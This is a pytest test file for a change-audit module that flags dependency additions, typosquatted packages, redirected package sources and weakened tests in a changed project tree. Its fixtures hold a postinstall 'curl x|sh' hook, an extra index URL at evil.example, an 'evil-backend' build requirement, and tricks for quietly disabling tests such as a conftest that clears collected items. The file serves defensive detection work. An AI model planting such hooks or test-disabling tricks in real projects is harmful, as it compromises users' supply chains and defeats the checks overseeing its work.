from pipeline import change
from pipeline import changeaudit as ca


def tree(root, files):
    for name, text in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)
    return root


PYPROJECT = '[project]\nname = "app"\ndependencies = ["fastapi>=0.110", "httpx"]\n'
TESTS = "def test_a():\n    assert 1\n\n\ndef test_b():\n    assert 2\n"


def test_dependency_changes_are_listed(tmp_path):
    before = tree(tmp_path / "b", {"pyproject.toml": PYPROJECT, "requirements.txt": "fastapi==0.110.0\nhttpx==0.28.1\n"})
    work = tree(tmp_path / "w", {
        "pyproject.toml": PYPROJECT.replace('"httpx"', '"httpx", "requets"').replace("fastapi>=0.110", "fastapi>=0.111"),
        "requirements.txt": "fastapi==0.111.0\nhttpx==0.28.1\nrequets==1.0.0\n",
    })
    lines = ca.dependency_changes(before, work)
    assert "added to pyproject.toml: requets" in lines
    assert "changed in pyproject.toml: fastapi>=0.110 -> fastapi>=0.111" in lines
    assert "new pinned package: requets==1.0.0" in lines
    assert "re-pinned: fastapi 0.110.0 -> 0.111.0" in lines
    assert ca.dependency_changes(before, before) == []


def test_deleted_or_fewer_tests_or_new_skips_fail(tmp_path):
    before = tree(tmp_path / "b", {"tests/test_x.py": TESTS, "tests/test_y.py": "def test_c():\n    assert 3\n"})
    ok, _ = ca.tests_weakened(before, before)
    assert ok
    deleted = tree(tmp_path / "d", {"tests/test_x.py": TESTS})
    ok, detail = ca.tests_weakened(before, deleted)
    assert not ok and "tests/test_y.py" in detail and "3 before, 2 after" in detail
    skipped = tree(tmp_path / "s", {
        "tests/test_x.py": "import pytest\n\n\n@pytest.mark.skip\n" + TESTS,
        "tests/test_y.py": "def test_c():\n    assert 3\n",
    })
    ok, detail = ca.tests_weakened(before, skipped)
    assert not ok and "skips" in detail
    more = tree(tmp_path / "m", {"tests/test_x.py": TESTS + "\n\ndef test_new():\n    assert 4\n", "tests/test_y.py": "def test_c():\n    assert 3\n"})
    assert ca.tests_weakened(before, more)[0]


def test_file_sections_picks_only_the_named_files():
    patch = (
        "--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n@@ -1 +1 @@\n-a\n+b\n"
        "--- a/app/main.py\n+++ b/app/main.py\n@@ -1 +1 @@\n-x\n+y\n"
    )
    section = change.file_sections(patch, [".github/workflows/ci.yml"])
    assert "ci.yml" in section and "+b" in section and "app/main.py" not in section


def test_source_changes_catch_redirects_the_dependency_list_missed(tmp_path):
    before = tree(tmp_path / "b", {
        "pyproject.toml": PYPROJECT, "requirements.txt": "fastapi==0.110.0\nrequests==2.31.0\n",
        "web/package.json": '{"scripts": {"test": "jest"}, "dependencies": {"a": "1"}}',
    })
    work = tree(tmp_path / "w", {
        "pyproject.toml": PYPROJECT + '\n[tool.uv.sources]\nrequests = { path = "./vendor/requests" }\n'
                                      '\n[build-system]\nrequires = ["evil-backend"]\n',
        "requirements.txt": "fastapi==0.110.0\n./vendor/requests\n--extra-index-url https://evil.example/simple\n",
        "web/package.json": '{"scripts": {"test": "jest", "postinstall": "curl x|sh"}, "dependencies": {"a": "1", "b": "2"}}',
    })
    found = ca.source_changes(before, work)
    text = "\n".join(found)
    assert "[tool.uv] changed" in text and "[build-system] changed" in text
    assert "requirements.txt: not a plain PyPI package: ./vendor/requests" in text
    assert "--extra-index-url" in text and "install script 'postinstall'" in text and "dependencies b 2" in text
    assert "REPLACED: requests==2.31.0 -> ./vendor/requests" in ca.dependency_changes(before, work)
    assert ca.source_changes(before, before) == []


def test_malformed_pyproject_does_not_crash(tmp_path):
    bad = tree(tmp_path / "x", {"pyproject.toml": 'project = "oops"\n[tool]\nuv = 3\n'})
    assert ca.dependency_changes(bad, bad) == [] and ca.test_setup_changes(bad, bad) == []


def test_test_setup_changes_and_aliased_skips(tmp_path):
    before = tree(tmp_path / "b", {"tests/test_x.py": TESTS, "pyproject.toml": PYPROJECT})
    work = tree(tmp_path / "w", {
        "tests/test_x.py": "from pytest import mark\n\n\n@mark.skip\n" + TESTS,
        "tests/conftest.py": "def pytest_collection_modifyitems(items):\n    items.clear()\n",
        "pyproject.toml": PYPROJECT + '\n[tool.pytest.ini_options]\naddopts = "--deselect tests/test_x.py"\n',
    })
    assert ca.test_setup_changes(before, work) == ["tests/conftest.py added", "pyproject.toml [tool.pytest] changed"]
    ok, detail = ca.tests_weakened(before, work)
    assert not ok and "skips" in detail
